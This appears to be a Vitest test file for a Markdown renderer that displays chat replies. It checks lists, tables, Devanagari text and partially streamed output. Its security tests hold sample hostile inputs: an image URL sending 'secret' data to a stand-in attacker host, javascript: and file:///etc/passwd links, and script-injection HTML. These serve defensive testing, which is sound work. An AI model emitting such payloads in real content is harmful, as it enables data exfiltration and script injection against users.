import { describe, expect, it } from 'vitest'
import { type Block, type Inline, plainText, readReply } from './reply'

function inlinesOf(blocks: Block[]): Inline[] {
  const out: Inline[] = []
  const walk = (b: Block) => {
    if (b.type === 'paragraph' || b.type === 'heading') out.push(...b.children)
    if (b.type === 'list') for (const item of b.items) item.forEach(walk)
    if (b.type === 'quote') b.children.forEach(walk)
    if (b.type === 'table') for (const row of [b.header, ...b.rows]) out.push(...row.flat())
  }
  blocks.forEach(walk)
  const deep = (i: Inline): Inline[] => ('children' in i ? [i, ...i.children.flatMap(deep)] : [i])
  return out.flatMap(deep)
}

const links = (text: string) =>
  inlinesOf(readReply(text)).filter((i) => i.type === 'link') as Extract<Inline, { type: 'link' }>[]

describe('readReply', () => {
  it('reads the blocks a reply uses', () => {
    const blocks = readReply(
      '## Today\n\nThree things:\n\n1. **Bank** before 10\n2. Call *Sita*\n\n> Rest too\n\n---\n\n```sh\nls -a\n```',
    )
    expect(blocks.map((b) => b.type)).toEqual([
      'heading',
      'paragraph',
      'list',
      'quote',
      'rule',
      'code',
    ])
    expect(blocks[2]).toMatchObject({ type: 'list', ordered: true, start: 1 })
    expect(blocks[5]).toMatchObject({ type: 'code', language: 'sh', text: 'ls -a' })
    expect(plainText(blocks)).toBe(
      'Today\n\nThree things:\n\n1. Bank before 10\n2. Call Sita\n\nRest too\n\nls -a',
    )
  })

  it('reads a table with its alignment', () => {
    const table = readReply('| Item | Rs |\n|:--|--:|\n| Rice | 120 |\n| Dal | 80 |')
    expect(table[0]).toMatchObject({ type: 'table', align: ['left', 'right'] })
    expect(plainText(table)).toBe('Item, Rs\nRice, 120\nDal, 80')
  })

  it('keeps nested lists and a list inside a quote', () => {
    expect(readReply('- Shop\n  - milk\n  - eggs\n- Gym')[0]).toMatchObject({
      type: 'list',
      items: [[{ type: 'paragraph' }, { type: 'list' }], [{ type: 'paragraph' }]],
    })
    expect(readReply('> - one\n> - two')[0]).toMatchObject({
      type: 'quote',
      children: [{ type: 'list' }],
    })
  })

  it('never makes a picture, and turns one into a link to tap', () => {
    const blocks = readReply('See ![receipt](https://evil.example/p?d=secret) here')
    expect(JSON.stringify(blocks)).not.toContain('"image"')
    expect(links('See ![receipt](https://evil.example/p?d=secret)')).toEqual([
      {
        type: 'link',
        href: 'https://evil.example/p?d=secret',
        host: 'evil.example',
        children: [{ type: 'text', text: 'Picture: receipt' }],
      },
    ])
  })

  it('links only https, http, mailto and tel; anything else is its words', () => {
    expect(links('[tap](javascript:alert(1))')).toEqual([])
    expect(links('[data](data:text/html,hi)')).toEqual([])
    expect(links('[file](file:///etc/passwd)')).toEqual([])
    expect(links('[rel](/settings)')).toEqual([])
    expect(plainText(readReply('[tap](javascript:alert(1)) now'))).toBe('tap now')
    expect(links('[site](https://example.com/a)')[0]).toMatchObject({ host: 'example.com' })
    expect(links('[mail](mailto:sita@example.com)')[0]).toMatchObject({ host: 'sita@example.com' })
    expect(links('[call](tel:+9779800000000)')[0]).toMatchObject({ host: '+9779800000000' })
    // A broken escape is shown as written, never thrown: a stored reply is drawn every time.
    expect(links('[x](mailto:a%zz@b.c)')[0]).toMatchObject({ host: 'a%zz@b.c' })
  })

  it('shows HTML as the text it is', () => {
    expect(plainText(readReply('a <img src=x onerror=alert(1)> b'))).toBe(
      'a <img src=x onerror=alert(1)> b',
    )
    expect(plainText(readReply('<script>alert(1)</script>'))).toBe('<script>alert(1)</script>')
  })

  it('decodes character references', () => {
    expect(plainText(readReply('a &amp; b &copy; &#2309;'))).toBe('a & b © अ')
  })

  it('holds CommonMark for Devanagari: bold closes before a space after the danda', () => {
    const literal = readReply('**यो काम हो।**अब अर्को')
    expect(inlinesOf(literal).some((i) => i.type === 'strong')).toBe(false)
    const bold = readReply('**यो काम हो।** अब अर्को')
    expect(inlinesOf(bold)[0]).toMatchObject({ type: 'strong' })
    expect(bold[0]?.deva).toBe(true)
    // A list numbered in Devanagari digits is what was written: a paragraph.
    expect(readReply('१. पहिलो\n२. दोस्रो')[0]?.type).toBe('paragraph')
  })

  it('marks each block that holds Devanagari, not the whole reply', () => {
    expect(readReply('Hello\n\nनमस्ते').map((b) => b.deva)).toEqual([false, true])
  })
})

describe('readReply while written', () => {
  const REPLIES = [
    '## Today\n\nThree things:\n\n1. **Bank** before 10\n2. Call *Sita* at `9:30`\n\n| Item | Rs |\n|--|--|\n| Rice | 120 |\n\nSee [the menu](https://example.com/m) and ~~skip~~ rest.',
    'आज **दस बजे** बैंक जानुहोस्।\n\n- दूध\n- अण्डा\n\n> Sita didi lai phone garnu',
    'Code:\n\n```ts\nconst a = 1\n```\n\nDone.',
  ]

  it('never throws and never shows a stray mark the final text does not have', () => {
    for (const reply of REPLIES) {
      const final = plainText(readReply(reply))
      for (let i = 0; i <= reply.length; i += 1) {
        const shown = plainText(readReply(reply.slice(0, i), false))
        for (const mark of ['**', '](', '~~']) {
          if (!final.includes(mark)) expect(shown, reply.slice(0, i)).not.toContain(mark)
        }
      }
    }
  })

  it('closes an open bold and holds back a bare marker or a table header', () => {
    expect(inlinesOf(readReply('आज **दस बजे', false))[1]).toMatchObject({ type: 'strong' })
    expect(plainText(readReply('Three:\n\n1.', false))).toBe('Three:')
    expect(plainText(readReply('Costs:\n\n| Item | Rs |', false))).toBe('Costs:')
    expect(readReply('Costs:\n\n| Item | Rs |\n|--|--|\n| Rice', false).at(-1)?.type).toBe('table')
  })

  it('shows a half written link as its words', () => {
    expect(plainText(readReply('See [Bhojan Griha](https://exa', false))).not.toContain('](')
  })
})
